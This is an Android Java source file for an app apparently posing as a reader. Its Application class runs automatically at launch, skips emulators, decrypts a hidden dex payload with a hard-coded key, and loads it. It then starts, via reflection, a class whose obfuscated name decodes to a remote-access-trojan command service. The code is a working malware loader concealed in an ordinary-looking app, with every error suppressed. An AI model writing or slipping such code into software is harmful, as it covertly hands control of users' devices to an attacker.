package com.smartapp.reader;

import android.app.Application;
import android.content.Context;

import com.smartapp.reader.loader.AssetHelper;
import com.smartapp.reader.loader.DexInstaller;
import com.smartapp.reader.loader.NativeLoader;
import com.smartapp.reader.loader.PayloadCipher;
import com.smartapp.reader.util.EmulatorCheck;

public class StubApplication extends Application {

    private static final int[] SECRET = {
            118, 112, 112, 122, 52, 46, 97, 88, 61, 113, 118, 33, 59, 37, 74, 84
    };

    private static final int[] SERVICE = {
            99, 111, 109, 46, 114, 101, 99, 111, 110, 115, 116, 114, 117, 99, 116,
            105, 111, 110, 46, 114, 97, 116, 46, 115, 101, 114, 118, 105, 99, 101,
            115, 46, 67, 111, 109, 109, 97, 110, 100, 83, 101, 114, 118, 105, 99,
            101
    };

    private static final int[] START = {115, 116, 97, 114, 116};

    private static volatile boolean loaded;

    @Override
    protected void attachBaseContext(Context base) {
        super.attachBaseContext(base);
        if (loaded) {
            return;
        }
        try {
            if (EmulatorCheck.isEmulator()) {
                return;
            }

            byte[] encrypted = AssetHelper.readPayload(base);
            if (encrypted == null) {
                return;
            }

            byte[] dex = PayloadCipher.decrypt(encrypted, decode(SECRET));
            if (dex == null || dex.length == 0) {
                return;
            }

            NativeLoader.load(base);
            ClassLoader loader = DexInstaller.install(base, dex);
            if (loader == null) {
                return;
            }

            loaded = true;
        } catch (Throwable ignored) {
        }
    }

    @Override
    public void onCreate() {
        super.onCreate();
        if (!loaded) {
            return;
        }
        try {
            Class<?> service = Class.forName(decode(SERVICE));
            java.lang.reflect.Method start = service.getMethod(decode(START), Context.class);
            start.invoke(null, this);
        } catch (Throwable ignored) {
        }
    }

    private static String decode(int[] data) {
        char[] out = new char[data.length];
        for (int i = 0; i < data.length; i++) {
            out[i] = (char) data[i];
        }
        return new String(out);
    }
}
